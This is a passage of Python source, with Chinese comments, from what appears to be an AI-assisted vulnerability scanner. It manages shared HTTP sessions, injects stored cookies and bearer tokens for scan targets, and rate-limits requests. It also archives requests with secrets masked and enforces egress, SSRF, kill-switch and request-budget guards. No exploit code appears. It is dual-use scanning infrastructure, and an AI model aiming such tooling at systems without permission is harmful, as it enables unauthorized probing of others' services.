      - 默认 fast-path：_SHARED_SESSION 已就绪且 target 未变化 -> 无锁直返，
        避免每条 HTTP 调用都串行排队在同一个 asyncio.Lock 上。
      - 懒初始化 / 切 target / 会话关闭：在 lock 保护内双检后再操作，
        保证并发下仍只生成一个 ClientSession。
      - connector 使用更大的 TCP 连接池 & keepalive 复用，避免每次握手。
    """
    global _SHARED_SESSION, _LAST_TARGET

    # reuse_shared_session=False 时禁止会话复用：关闭并置空，强制每次新建
    if not settings.reuse_shared_session and _SHARED_SESSION is not None:
        if not _SHARED_SESSION.closed:
            await _SHARED_SESSION.close()
        _SHARED_SESSION = None
        _LAST_TARGET = None

    # --- fast path: 绝大多数请求走这里，零锁等待 ---
    if (
        target is None
        and _SHARED_SESSION is not None
        and not _SHARED_SESSION.closed
        and _session_loop_alive(_SHARED_SESSION)
    ):
        return _SHARED_SESSION

    # --- slow path: 初始化 / 切 target / 重启 closed session ---
    async with _SHARED_SESSION_LOCK:
        # 2026-11-05（爬虫 Session is closed 翻案·方案B）：target 比对先做
        # 尾斜杠归一化——CLI 传 `http://t/` 而探测层传 `http://t`（rstrip 后）
        # 时，原样字符串比对误判「切 target」直接 close 共享会话，把持有旧
        # 引用的爬虫/迭代探索器全部毒哑。同一 URL 两种写法必须视为同一目标。
        _norm_t = lambda u: (u or "").rstrip("/")  # noqa: E731
        if (
            target
            and _norm_t(target) != _norm_t(_LAST_TARGET)
            and _SHARED_SESSION is not None
        ):
            # 2026-10-03：原为无条件 `await close()`，会把**正被他人持有**的会话抽走
            # （见文件头"共享会话租约"注释）。改为按租约判定：有人用就先记账。
            await _close_if_unleased(_SHARED_SESSION)
            _SHARED_SESSION = None
            _LAST_TARGET = None

        if (
            _SHARED_SESSION is None
            or _SHARED_SESSION.closed
            or not _session_loop_alive(_SHARED_SESSION)
        ):
            # 连接池：瓶颈2 关键调参
            #   limit=200          全局并发连接（默认100太小，扫描场景明显不够）
            #   limit_per_host=40  单主机并发（之前 30，调大以配合 semaphore 并发）
            #   ttl_dns_cache=300  DNS 缓存 5 分钟（减少 getaddrinfo 调用）
            #   force_close=False  keepalive 复用（默认 false）
            connector = aiohttp.TCPConnector(
                ssl=False,
                limit=settings.http_pool_limit,
                limit_per_host=settings.http_pool_limit_per_host,
                ttl_dns_cache=settings.http_dns_cache_ttl,
                force_close=False,          # 优化6：keepalive 复用
                keepalive_timeout=settings.http_keepalive_timeout,
            )
            timeout = aiohttp.ClientTimeout(total=settings.timeout, connect=settings.http_connect_timeout)
            _SHARED_SESSION = aiohttp.ClientSession(
                connector=connector,
                timeout=timeout,
                # 2026-10-03 接 `settings.extra_headers`（此前字段零消费 ⇒ 设 EXTRA_HEADERS 无效，
                # HackerOne 等需要自定义头的目标无法带请求头）。声明默认 {}，默认行为不变。
                # 放在 user_agent **之后**合并：允许用户覆盖 UA，但仅限本项显式配置。
                # 范围说明：这里只覆盖走共享会话的主出口；`core/http_client.py` 与各直连
                # aiohttp 调用点（少数）未接，属独立一轮工作。
                headers={"User-Agent": settings.user_agent, **(settings.extra_headers or {})},
            )
            # 登记簿兜底：`close_shared_session()` 已存在，但调用点可能被
            # `if session is not None` 之类的门槛跳过（DAG/多目标路径实测如此）。
            # 登记后收尾的 `close_all_registered_sessions()` 必然扫到它。
            # 安全性：`get_shared_session()` 对已关闭会话会重建（见上方判断），
            # 故"提前关闭"不会让后续请求拿到死会话。
            # 2026-10-20：记录创建时的事件循环，供 _session_loop_alive 复用校验。
            global _SESSION_LOOP
            try:
                _SESSION_LOOP = asyncio.get_running_loop()
            except RuntimeError:
                _SESSION_LOOP = None
            register_session(_SHARED_SESSION)
            _LAST_TARGET = target
            await _load_and_filter_cookies(_SHARED_SESSION, target)
        elif target and _norm_t(target) != _norm_t(_LAST_TARGET):
            _LAST_TARGET = target
            _SHARED_SESSION.cookie_jar.clear()
            reset_http_budget()  # 换目标 ⇒ 重置单目标请求预算
            await _load_and_filter_cookies(_SHARED_SESSION, target)

        return _SHARED_SESSION


async def _load_and_filter_cookies(session: aiohttp.ClientSession, target: Optional[str] = None):
    """加载并过滤 Cookie - 增强容错"""
    if not target:
        return

    parsed = urllib.parse.urlparse(target)
    host = parsed.hostname
    if not host:
        return
    if host.startswith('www.'):
        host = host[4:]

    cookie_file = _get_cookie_file_path(host)

    # 目标专属文件不存在时，回退到父域名文件（如 app.box.com -> box.com）
    if not cookie_file.exists():
        fallback_parts = host.split(".")
        for i in range(1, len(fallback_parts)):
            parent = ".".join(fallback_parts[i:])
            parent_file = _get_cookie_file_path(parent)
            if parent_file.exists():
                cookie_file = parent_file
                logger.info(f"📂 目标 Cookie 文件不存在，回退到父域名文件: {parent}")
                break


    if not cookie_file.exists():
        return

    try:
        with open(cookie_file, 'r', encoding='utf-8') as f:
            if HAS_PORTALOCKER:
                portalocker.lock(f, portalocker.LOCK_SH)
                data = json.load(f)
                portalocker.unlock(f)
            else:
                data = json.load(f)
        data = decode_cookie_store(data)  # 密文信封自动解密；明文原样返回
    except json.JSONDecodeError as e:
        logger.warning(f"⚠️ Cookie 文件损坏: {cookie_file} - {e}，尝试恢复备份...")
        backup_file = cookie_file.with_suffix('.json.bak')
        if backup_file.exists():
            try:
                with open(backup_file, 'r', encoding='utf-8') as f:
                    if HAS_PORTALOCKER:
                        portalocker.lock(f, portalocker.LOCK_SH)
                        data = json.load(f)
                        portalocker.unlock(f)
                    else:
                        data = json.load(f)
                data = decode_cookie_store(data)
                logger.info(f"✅ 从备份恢复 Cookie: {backup_file}")
                # 恢复主文件（统一加密落盘）
                _atomic_write_json(cookie_file, encode_cookie_store(data))
            except Exception as e2:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.warning(f"⚠️ 备份恢复失败: {e2}")
                return
        else:
            return
    except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        logger.warning(f"⚠️ 读取 Cookie 文件失败: {e}，跳过")
        return

    injected_count = 0
    auth_candidates = {}  # domain -> Authorization 值（已规范化带 Bearer 前缀）
    for domain, cookies in data.items():
        # `_meta` 等以 `_` 开头的键是 cookie 文件的元数据（last_update/source），
        # 不是域名 —— 跳过，否则会被当成一个 host 注入两条伪 Cookie 并计入
        # "已注入 N 个域的凭证"（统计虚高）。
        if str(domain).startswith("_"):
            continue
        # 兼容脏数据：cookies 必须是 {name: value} 对象。历史文件里混进过
        # `boxsessid: "<字符串>"` 这类裸条目，遍历到它会对 str 调 .items()
        # 抛 AttributeError，被外层 except 捕获后直接 return —— 导致整批
        # Cookie 注入中断、统计丢失。这里跳过异常条目而不是整体放弃。
        if not isinstance(cookies, dict):
            logger.warning(f"⚠️ Cookie 条目格式异常（应为对象）: {domain}，已跳过")
            continue
        url_obj = URL(f"http://{domain}")
        for key, value in cookies.items():
            session.cookie_jar.update_cookies({key: value}, response_url=url_obj)
            if key.lower() == "authorization" and isinstance(value, str) and value.strip():
                candidate = value.strip()
                if not candidate.startswith(("Bearer ", "Basic ")):
                    candidate = f"Bearer {candidate}"
                auth_candidates[domain] = candidate
        injected_count += 1

    logger.info(f"✅ 已注入 {injected_count} 个域的凭证")

    # 把 Authorization cookie 提升为 HTTP 请求头（Box 等 OAuth 站点用 Bearer 头认证）
    if auth_candidates:
        chosen = None
        if host in auth_candidates:
            chosen = auth_candidates[host]
        else:
            for d, val in auth_candidates.items():
                if d == host or d.endswith("." + host) or host.endswith("." + d):
                    chosen = val
                    break
        if chosen is None:
            chosen = next(iter(auth_candidates.values()))
        try:
            session._default_headers["Authorization"] = chosen
            logger.info("✅ 已将 Authorization 提升为请求头（Bearer 认证生效）")
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"设置 Authorization 头失败: {e}")


async def close_shared_session():
    """关闭共享会话。**有活跃租约时不关闭**（否则会关掉别人正在用的会话）。"""
    global _SHARED_SESSION, _PENDING_CLOSE_SESSIONS
    async with _SHARED_SESSION_LOCK:
        session, _SHARED_SESSION = _SHARED_SESSION, None
        pending, _PENDING_CLOSE_SESSIONS = list(_PENDING_CLOSE_SESSIONS), []
        if _SHARED_SESSION_LEASES > 0:
            # 仍有人持有：把当前会话也记账，等最后一个租约释放时再关
            if session is not None and not session.closed:
                _PENDING_CLOSE_SESSIONS.append(session)
            return
        for s in [session, *pending]:
            if s is None or s.closed:
                continue
            try:
                await s.close()
            except Exception:  # noqa: BLE001 - 关会话失败绝不外抛（收尾路径）
                audit_suppressed()


# ============================================================
# 自建会话登记簿（2026-09-19）
# ============================================================
# 见 docs/records/incidents/2026-09-19-unclosed-client-session.md —— `Unclosed client
# session` 曾在每个目标收尾必出（自建 ClientSession 没有统一关闭出口）。
# 收口方式（纪律）：凡是**扫描期自建**的长生命周期会话，建好后 `register_session(s)`；
# 收尾（scan_runner finally）调一次 `close_all_registered_sessions()`。
# 设计约束：弱引用集合（不阻止 GC、不制造强引用环）、幂等（关过的跳过、
# 关完清空）、静默（单个 close 失败绝不外抛，绝不影响出报告）。
_REGISTERED_SESSIONS: "weakref.WeakSet[aiohttp.ClientSession]" = weakref.WeakSet()


def register_session(session) -> bool:
    """登记一个自建 aiohttp 会话，供收尾统一关闭。

    幂等、静默：重复登记 / 不可弱引用 / 传入 None 都只是无事发生。
    返回是否登记成功（调用方无需关心，仅便于测试与排障）。
    """
    try:
        if session is None:
            return False
        _REGISTERED_SESSIONS.add(session)
        return True
    except TypeError:
        # 不支持弱引用的对象：忽略（收尾扫不到它，不因此中断主流程）
        return False
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        audit_suppressed()
        return False


async def close_all_registered_sessions() -> int:
    """关闭登记簿里所有"尚未关闭"的自建会话，返回实际关闭数。

    语义保证（供 scan_runner 收尾调用）：
      · **幂等**：已关闭的跳过；无论成败都清空登记簿（下次扫描重新登记）；
      · **静默**：单个会话 close() 抛异常只吞掉并继续，本函数永不外抛；
      · 弱引用已失效（对象被 GC）的条目自然消失，不影响计数。
    """
    try:
        pending = list(_REGISTERED_SESSIONS)
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return 0
    closed = 0
    for sess in pending:
        try:
            if sess is None or getattr(sess, "closed", True):
                continue
            await sess.close()
            closed += 1
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            audit_suppressed()
    try:
        _REGISTERED_SESSIONS.clear()
    except Exception:  # noqa: BLE001
        audit_suppressed()
    if closed:
        logger.debug(f"🔒 已关闭 {closed} 个扫描期自建 aiohttp 会话")
    return closed


# ============================================================
# 限流器
# ============================================================
class _RateLimiter:
    """代理：统一使用 ai.v100.rate_limiter.AdaptiveRateLimiter 作为唯一实现。
    为避免 core/utils ↔ ai.v100.rate_limiter ↔ core.settings 的循环导入，
    将 impl 初始化放在首次 acquire() 时懒加载。"""

    # 2026-09-24：HTTP 通道使用独立桶名，与 LLM 模型桶（"glm-4-flash" 等默认名）
    # 命名隔离。虽然 core/utils 的 impl 是独立实例（record_success 的 LLM 抬升
    # 不会传导过来），但共用默认模型名曾让 429 降速/容量探测的 set_qps 语义
    # 靠"默认参数恰好对上"维持，任何一侧改默认名都会静默错位。
    HTTP_BUCKET = "http_target"

    def __init__(self, rate: float):
        self._rate = float(rate or 0.0)
        self._impl = None
        self._init_lock = None  # asyncio.Lock 也不要在模块 import 时创建？保留 None
        # 2026-10-22：HTTP 桶可观测计数器（qps 由 property 读取，含被 property setter 应用的值）
        self._http_stats = {"acquire": 0, "wait_s": 0.0, "success": 0, "failure": 0}

    async def _ensure_impl(self):
        if self._impl is not None:
            return
        if self._init_lock is None:
            self._init_lock = asyncio.Lock()
        async with self._init_lock:
            if self._impl is not None:
                return
            # ★ 懒加载：避免模块级循环导入 ★
            from vulnclaw.ai.v100.rate_limiter import AdaptiveRateLimiter
            self._impl = AdaptiveRateLimiter(max(int(self._rate), 1))

    @property
    def rate(self) -> float:
        """当前生效 QPS。2026-10-22 起为 property：setter 会同步到 impl 内部 _model_qps。

        历史缺陷：_global_rate_limit.rate = new_qps 只改代理属性，AdaptiveRateLimiter
        内部 _model_qps['http_target'] 仍是旧值 ⇒ 429 降速/容量探测结果对真实发包
        毫无影响（core/utils.py 曾有两处 :1919/:1951 直改 .rate）。
        """
        return float(getattr(self, "_rate", 0.0) or 0.0)

    @rate.setter
    def rate(self, qps):
        try:
            self._rate = float(qps or 0.0)
        except Exception:  # noqa: BLE001
            return
        _impl = self._impl
        if _impl is None:
            # impl 尚未创建：记录值即初始值，_ensure_impl 会用它初始化。
            return
        try:
            _loop = asyncio.get_running_loop()
        except RuntimeError:  # noqa: BLE001 - 无事件循环时只记录，等下次 acquire 时生效
            return
        _loop.create_task(_impl.set_qps(self._rate, self.HTTP_BUCKET))

    async def acquire(self, tokens: int = 1):
        await self._ensure_impl()
        # AdaptiveRateLimiter.acquire 语义等价（单令牌获取），兜底兼容旧签名
        _stats = self._http_stats
        _stats["acquire"] += max(1, int(tokens))
        _waited = 0.0
        for _ in range(max(1, int(tokens))):
            _waited += float(await self._impl.acquire(self.HTTP_BUCKET) or 0.0)
        _stats["wait_s"] += _waited
        return _waited

    async def set_qps(self, qps: float):
        """运行时动态调整全局 HTTP 限流 QPS（目标容量探测结果应用）。"""
        self._rate = float(qps or 0.0)  # 直写后备字段，避免 property setter 重复排一次 set_qps
        await self._ensure_impl()
        await self._impl.set_qps(qps, self.HTTP_BUCKET)


_global_rate_limit = _RateLimiter(settings.rps)


def clamp_qps_to_rps(qps: float) -> float:
    """外部来源（容量探测等）的 QPS 建议必须钳制在操作者配置口径内。

    背景（2026-09-24）：容量探测 safe_qps 封顶 target_probe_qps_cap（默认 50），
    不感知 RPS 配置；曾把 RPS=3 的会话抬到 ~5.6 QPS——突破 HackerOne 政策口径。
    只降不升（orchestrator 的 _probed_qps 分支本就如此），下限由 set_qps 的
    _min_qps 保证。异常时原样返回（不因钳制失败阻塞应用）。
    """
    try:
        return round(min(float(qps), max(float(settings.rps), 0.5)), 2)
    except Exception:  # noqa: BLE001 - 钳制失败绝不影响调用方
        try:
            return float(qps)
        except Exception:  # noqa: BLE001
            return 0.0



# ============================================================
# 方案 B：HTTP 请求/响应归档（2026-09-19）
# ============================================================
# 目标：把扫描期间的逐请求明细落盘为 JSONL，供人/AI 排查"为什么这个 payload
# 没报/报了"（现状只有 finding 证据字段与 HTTP 归档）。设计取舍：
#   · 默认关闭（HTTP_ARCHIVE=false）→ 出口处只多读一次 settings 属性，其余零开销；
#   · 默认只归档"候选/异常"（HTTP_ARCHIVE_FULL=false）→ 真实扫描里全量 JSONL 是
#     几十万行 / GB 级，且绝大多数是无关的 200 静态资源。候选 = 状态码 >=400 /
#     3xx 外跳 / 请求失败(无响应) / 引擎显式 mark_http_archive_candidate()；
#   · 候选判定**只用响应自身特征**，不引入与基线/上下文的耦合（基线跨轮会变，
#     耦合后归档逻辑会反过来影响检测主链路）；
#   · 敏感头默认脱敏（只留 名/长度/sha256 前 8 位），body 截断，单文件超 64MB 滚动；
#   · 任何归档异常一律吞掉（audit_suppressed），绝不影响请求本身与主流程。
_ARCHIVE_DIRNAME = "http_archive"
_ARCHIVE_MAX_BYTES = 64 * 1024 * 1024  # 单文件上限，超出滚动为 *.jsonl.1
_ARCHIVE_SENSITIVE_HEADERS = frozenset({
    "cookie", "set-cookie", "authorization", "x-auth-token", "x-api-key",
    "proxy-authorization",
})
_ARCHIVE_SELF_FILE = os.path.abspath(__file__)
# 标准库目录（Windows 下 site-packages 亦在其下）：用于把 asyncio/aiohttp 等
# 框架帧从 "caller" 推断里剔除——它们对定位"是哪个引擎发的请求"毫无帮助。
_ARCHIVE_STDLIB_DIR = os.path.dirname(os.path.abspath(os.__file__))
# 显式候选标记（引擎在"疑似命中/需复核"时调用，作用于**紧随其后**的请求）。
# contextvars 语义：asyncio 下每个 task 持有独立副本，不会跨并发任务串味。
_ARCHIVE_CANDIDATE_MARK: "contextvars.ContextVar[Optional[str]]" = contextvars.ContextVar(
    "vulnclaw_http_archive_candidate", default=None
)
_ARCHIVE_PATH: Optional[str] = None  # 本进程的归档文件（懒创建，避免无归档时建目录/建文件）


def mark_http_archive_candidate(reason: str) -> None:
    """把**紧随其后的那个 HTTP 请求**标记为归档候选（仅在 HTTP_ARCHIVE 开启时有意义）。

    用法（引擎侧，无需改动本模块）：在"疑似命中/需要人工复核"的请求前调用一次即可；
    标记是一次性的，被下一个归档判定消费。任何失败都静默——它绝不能影响扫描。

    ⛔⛔ **未接线（2026-10-07 核实，T4-2 决策）** —— 本函数在 `src/` 下**零调用**。

    证据（AST 的 `Call` 节点遍历，不是文本查找——`config/settings.py` 的字段注释里
    写了本函数名，用文本查会得到假阳性"已接线"）：`src/**/*.py` 命中数 = 0。

    后果：归档判定的 5 条候选来源里，「引擎显式标记」这一条**恒为 False**。
    也就是说**一条"返回 200 但疑似命中"的请求（正是本函数的设计目标）不会被归档**
    —— 而 `settings.py` 里开归档的目的正是"排查为什么这个 payload 没报/报了"，
    最需要留痕的那一类恰好留不下。

    同类"声明≠接线"取证：全仓"需人工复核/candidate_reason"命中的都是 finding 的
    description/evidence 文本（如 `engines/web_xss_engines.py:604`），**不触发任何归档标记**。

    若将来要接线：`tests/test_t4_archive_mark_leak.py::TestProductionWiringStatus`
    会转红（属预期），届时请同步更新本段与 T4-2 决策文档
    `docs/records/incidents/2026-10-07-t4-2-archive-candidate-unwired.md`。

    ⚠️ 开关关闭时**不留标记**（2026-10-07 修）。原因：标记的唯一消费点在
    `_archive_http_exchange`，而该函数**第一条语句**就是 `if not settings.http_archive:
    return` —— 开关关着时消费点根本到不了，标记会滞留在 ContextVar 里。
    而 `ContextVar.set()` 写的是**当前上下文**：`asyncio.run` 的 Task 只继承一份
    **副本**，Task 内的 `set(None)` 清不掉外层留下的那份。于是标记会跨请求/跨测试
    泄漏，等开关被后续代码打开时，"本该跳过的干净 200"会被上一个请求的残留理由
    强制拉进归档（实测：干净 200 被记成 candidate=True，reason=上一次的理由）。
    这就是"单跑全绿、合跑红"与"期望 1 实际 3"的一个确定机制。
    """
    try:
        if not settings.http_archive:
            return  # 开关关着 ⇒ 不会有任何归档判定来消费它 ⇒ 别写标记
        _ARCHIVE_CANDIDATE_MARK.set(str(reason or "marked")[:120])
    except Exception:  # noqa: BLE001 - 标记失败绝不能影响主流程
        audit_suppressed()


def _archive_file_path() -> str:
    """本进程归档文件路径（懒创建；名=时间戳_pid_随机）。"""
    global _ARCHIVE_PATH
    if _ARCHIVE_PATH is None:
        d = Path(PROJECT_CACHE_DIR) / _ARCHIVE_DIRNAME
        d.mkdir(parents=True, exist_ok=True)
        _ARCHIVE_PATH = str(
            d / f"{time.strftime('%Y%m%d_%H%M%S')}_{os.getpid()}_{os.urandom(3).hex()}.jsonl"
        )
    return _ARCHIVE_PATH


def _reset_http_archive_state() -> None:
    """重置归档进程内状态（文件路径 + 候选标记）；供测试与长驻进程复用。"""
    global _ARCHIVE_PATH
    _ARCHIVE_PATH = None
    try:
        _ARCHIVE_CANDIDATE_MARK.set(None)
    except Exception:  # noqa: BLE001
        audit_suppressed()


def _archive_open_append(path: str):
    """以行缓冲追加方式打开归档文件（单独抽出：便于测试模拟"打开文件失败"）。"""
    return open(path, "a", encoding="utf-8", newline="\n")


def _archive_mask_secret(name: str, value) -> Dict:
    """敏感值 → {name,len,sha256_8}，**绝不落原值**。"""
    raw = value if isinstance(value, str) else ("" if value is None else str(value))
    return {
        "name": name,
        "len": len(raw),
        "sha256_8": hashlib.sha256(raw.encode("utf-8", "replace")).hexdigest()[:8],
    }


def _archive_sanitize_headers(headers, raw_secrets: bool) -> Dict:
    """头字典 → 可落盘形态；敏感头（除非 raw_secrets）只留长度与哈希。"""
    out: Dict = {}
    for k, v in (headers or {}).items():
        name = str(k)
        if not raw_secrets and name.lower() in _ARCHIVE_SENSITIVE_HEADERS:
            out[name] = _archive_mask_secret(name, v)
        else:
            out[name] = v if isinstance(v, str) else str(v)
    return out


def _archive_truncate(text, limit: int) -> Tuple[str, bool]:
    """截断到 limit 个字符，返回 (文本, 是否截断)。"""
    if not isinstance(text, str):
        text = "" if text is None else str(text)
    if limit <= 0 or len(text) <= limit:
        return text, False
    return text[:limit], True


def _archive_body_text(body) -> str:
    """请求体 → 文本（bytes 按 utf-8 尽力解码；dict/list 走 JSON）。"""
    if body is None:
        return ""
    if isinstance(body, str):
        return body
    if isinstance(body, (bytes, bytearray)):
        return bytes(body).decode("utf-8", "replace")
    try:
        return json.dumps(body, ensure_ascii=False, default=str)
    except Exception:  # noqa: BLE001
        return str(body)


def _archive_is_external_redirect(url: str, headers) -> bool:
    """3xx 且 Location 指向外部域（跨站跳转常是被忽略的检测/利用信号）。"""
    loc = ""
    for k, v in (headers or {}).items():
        if str(k).lower() == "location":
            loc = str(v)
            break
    if not loc:
        return False
    try:
        dst = (urllib.parse.urlparse(loc).hostname or "").lower()
        src = (urllib.parse.urlparse(url).hostname or "").lower()
    except Exception:  # noqa: BLE001
        return False
    if not dst or not src:
        return False  # 相对跳转 = 站内
    return dst != src and not dst.endswith("." + src)


def _archive_frame_label(frame) -> Optional[str]:
    """栈帧 → "file:line"；本模块或标准库/框架帧返回 None（不是业务调用方）。"""
    try:
        fname = os.path.abspath(frame.f_code.co_filename)
    except Exception:  # noqa: BLE001
        return None
    if fname == _ARCHIVE_SELF_FILE or fname.startswith(_ARCHIVE_STDLIB_DIR + os.sep):
        return None
    return f"{os.path.basename(fname)}:{frame.f_lineno}"


def _archive_caller() -> str:
    """调用方 "file:line"（最近的**业务**栈帧；只在真正归档时计算）。

    两条路径，缺一不可：
      ① 异步：被事件循环恢复的协程帧，其 `f_back` 指向 asyncio 内部（实测恒为
         `events.py:NN`，零信息量），真实调用关系只在 Task 的 **await 链**里 ——
         故用 `Task.get_stack()` 取 `_http_request` 帧之前最近的业务帧；
      ② 同步（sync_get/sync_post）：直接按 `f_back` 上溯即可。
    本模块自身与标准库/第三方库（asyncio/aiohttp/…）的帧一律跳过。
    """
    try:
        task = None
        try:
            task = asyncio.current_task()
        except RuntimeError:
            task = None  # 无运行中的事件循环（同步路径）
        if task is not None:
            frames = task.get_stack(limit=None) or []
            idx = -1
            for i, fr in enumerate(frames):
                if (fr.f_code.co_name == "_http_request"
                        and os.path.abspath(fr.f_code.co_filename) == _ARCHIVE_SELF_FILE):
                    idx = i
                    break
            if idx > 0:  # 有外层业务协程时，取紧邻 _http_request 的那个
                for fr in reversed(frames[:idx]):
                    label = _archive_frame_label(fr)
                    if label:
                        return label
        frame = sys._getframe(1)
        while frame is not None:
            label = _archive_frame_label(frame)
            if label:
                return label
            frame = frame.f_back
    except Exception:  # noqa: BLE001
        audit_suppressed()
    return ""


def _archive_write_line(line: str) -> None:
    """追加一行 JSONL；文件超 64MB 先滚动为 *.jsonl.1（用 os.replace，不删文件）。"""
    path = _archive_file_path()
    try:
        if os.path.exists(path) and os.path.getsize(path) >= _ARCHIVE_MAX_BYTES:
            os.replace(path, path + ".1")
    except OSError:
        audit_suppressed()
    with _archive_open_append(path) as f:
        f.write(line)


def _archive_http_exchange(
    method: str,
    url: str,
    req_headers: Optional[Dict] = None,
    req_body=None,
    result: Optional[Tuple[int, str, Dict]] = None,
    elapsed_ms: float = 0.0,
    error: str = "",
    candidate: Optional[bool] = None,
) -> None:
    """归档一次 HTTP 交换（候选过滤 + 脱敏 + 截断 + 全异常静默）。

    热路径约定：**第一条语句**就是开关判定，关闭时立即返回（不做任何字符串
    处理/栈回溯/JSON 构造）。返回 None，永不抛异常。
    """
    if not settings.http_archive:
        return
    try:
        full = bool(settings.http_archive_full)
        status, text, resp_headers = result if result else (0, "", {})

        marked = _ARCHIVE_CANDIDATE_MARK.get()
        if marked is not None:
            _ARCHIVE_CANDIDATE_MARK.set(None)  # 一次性标记，只作用于紧随其后的请求

        if candidate is None:
            candidate = bool(
                marked                       # 引擎显式标记（疑似命中）
                or error                     # 请求失败（超时/拒连/网络错误）
                or status == 0               # 无响应
                or status >= 400             # 异常状态码
                or (300 <= status < 400 and _archive_is_external_redirect(url, resp_headers))
            )
        if not full and not candidate:
            return

        body_limit = max(0, int(settings.http_archive_max_body_kb or 0)) * 1024
        raw_secrets = bool(settings.http_archive_raw_secrets)
        req_body_text, req_trunc = _archive_truncate(_archive_body_text(req_body), body_limit)
        resp_body_text, resp_trunc = _archive_truncate(text, body_limit)

        record = {
            "ts": round(time.time(), 3),
            "method": method,
            "url": url,
            "status": status,
            "elapsed_ms": round(elapsed_ms, 1),
            "candidate": bool(candidate),
            "candidate_reason": marked or (error[:200] if error else ""),
            "req_headers": _archive_sanitize_headers(req_headers, raw_secrets),
            "req_body": req_body_text,
            "req_body_truncated": req_trunc,
            "resp_headers": _archive_sanitize_headers(resp_headers, raw_secrets),
            "resp_body": resp_body_text,
            "resp_body_truncated": resp_trunc,
            "caller": _archive_caller(),
        }
        _archive_write_line(json.dumps(record, ensure_ascii=False, default=str) + "\n")
    except Exception:  # noqa: BLE001 - 归档失败绝不影响主流程/请求本身
        audit_suppressed()


# ============================================================
# HTTP 请求核心（修复：状态码500重试）
# ============================================================
# 优化2: 超时分档 —— 静态资源等 5s 不响应就该放弃；API 类给 20s；其余沿用全局设置
_STATIC_TIMEOUT_EXTS = (
    '.css', '.js', '.png', '.jpg', '.jpeg', '.gif', '.svg', '.ico', '.bmp',
    '.woff', '.woff2', '.ttf', '.eot', '.otf', '.map', '.webp', '.avif',
    '.mp4', '.webm', '.mp3', '.ogg', '.wav',
)
_API_PATH_KEYWORDS = ('/api/', '/graphql', '/rest/', '/v1/', '/v2/', '/v3/')


def _timeout_for_url(url: str, default: int) -> int:
    """按 URL 类型分档超时（静态 5s / API 20s / 其他 default）。"""
    try:
        path = urllib.parse.urlparse(url or "").path.lower()
    except Exception:  # noqa: BLE001
        return default
    if any(path.endswith(ext) for ext in _STATIC_TIMEOUT_EXTS):
        return min(5, default)
    if any(kw in path for kw in _API_PATH_KEYWORDS):
        return min(20, default)
    return default


_UNSET = object()  # 哨兵：区分"未传 proxy"（沿用配置）与"显式 proxy=None"（明确直连）


def _egress_ssrf_block_reason(url: str) -> Optional[str]:
    """工作流8：出站白名单 + 平台级 SSRF/DNS-rebinding 统一检查（同步）。

    供 aiohttp 主链路（_http_request）与 requests 兼容链路（sync_get/sync_post）复用，
    与 httpx 路径（http_client._http2_request）同源 —— 默认
    （EGRESS_ALLOWLIST 为空 且 SSRF_GUARD != "1"）零 import、零开销返回 None，
    行为与旧版完全一致；命中返回拦截原因字符串，调用方据此返回 (0, 原因, {})。
    """
    # 2026-10-05 修：原判 `str(settings.ssrf_guard) == "1"` 与 check_ssrf 的
    # 真值解析（1/true/yes/on/enable/enabled）口径分裂 ⇒ SSRF_GUARD=true 时 httpx
    # 通道拦截、aiohttp 主链路静默不检查。改为只判"配没配"，真值留给 check_ssrf。
    if not (settings.egress_allowlist or str(settings.ssrf_guard or "").strip()):
        return None
    from vulnclaw.core.http_client import (
        check_egress, check_ssrf, EgressBlockError, SSRFGuardError,
    )
    try:
        check_egress(url)
        check_ssrf(url)
    except (EgressBlockError, SSRFGuardError) as exc:
        logger.warning(f"🛡️ 出站安全防护拦截请求 {url}: {exc}")
        return str(exc)
    return None


def _kill_switch_block_reason(url: str) -> Optional[str]:
    """执行控制平面第一道闸：操作员全局急停（供三条出站路径复用，同步）。

    判定、TTL 缓存与"先落台账再抛"**全部委托** `core/http_client.py::check_kill_switch`
    —— 全平台只有这一份实现（本仓纪律：绝不新建第二套判定/缓存/落账）。本函数只做
    "异常 → 返回值" 的形态适配，与 `_egress_ssrf_block_reason` 同款：命中返回拦截
    原因字符串，调用方据此返回 `(0, 原因, {})`（与超时/网络错误同一约定，不抛异常
    中断主流程）。

    默认（`settings.kill_switch_file` 为空串）= 不启用 ⇒ **零 import、零 stat** 返回
    None，与改动前逐字节一致。惰性 import 理由：`http_client` 只在函数体内
    （`check_request_budget` :425）反向 import 本模块，模块级不成环；此处仍走函数内
    import，一是与本文件既有约定一致（:1132 / :2196），二是默认配置下连
    `http_client`（及其可选依赖 httpx）都不加载。
    """
    if not str(settings.kill_switch_file or "").strip():
        return None
    from vulnclaw.core.http_client import KillSwitchError, check_kill_switch
    try:
        check_kill_switch(url)
    except KillSwitchError as exc:
        # 日志与落账都在 check_kill_switch 内部完成（唯一真源），此处不重复打印。
        return str(exc)
    return None


def _request_budget_block_reason(url: str) -> Optional[str]:
    """执行控制平面第二道闸：单目标请求预算（供**自己发请求**的出口复用，同步）。

    与 aiohttp 主链路 / httpx 收口**共用同一计数器**：直接复用
    `core/http_client.py::check_request_budget`，后者内部走本模块既有的
    `effective_http_budget` / `http_budget_exhausted` / `_count_http_request`
    （`_HTTP_REQ_COUNT`），不新建第二套预算状态。

    默认（`http_max_requests_per_target <= 0`）= 不限 ⇒ `check_request_budget`
    首行即返回，**连计数都不做** ⇒ 默认配置下调用本函数零行为变化。
    """
    if int(settings.http_max_requests_per_target or 0) <= 0:
        return None
    from vulnclaw.core.http_client import BudgetExceededError, check_request_budget
    try:
        check_request_budget(url)
    except BudgetExceededError as exc:
        # 落账在 check_request_budget 内部完成（唯一真源）。
        return str(exc)
    return None


# ============================================================
# 请求活性心跳 + 代理出口（2026-09-20，真扫实证驱动）
# 见 docs/records/incidents/2026-09-20-bare-session-bypass-burp.md
# ============================================================
_LAST_REQUEST_TS: float = 0.0


def seconds_since_last_request() -> float:
    """距最近一次**真实发出**的 HTTP 请求过了多少秒。

    用途：进度心跳（`scan_main._run_scan_with_exit_cleanup`）。收尾阶段（AI 分析 /
    PoC 生成 / 报告渲染）按设计不发目标请求 —— 这个数字把"正常收尾"与"真卡死"分开。
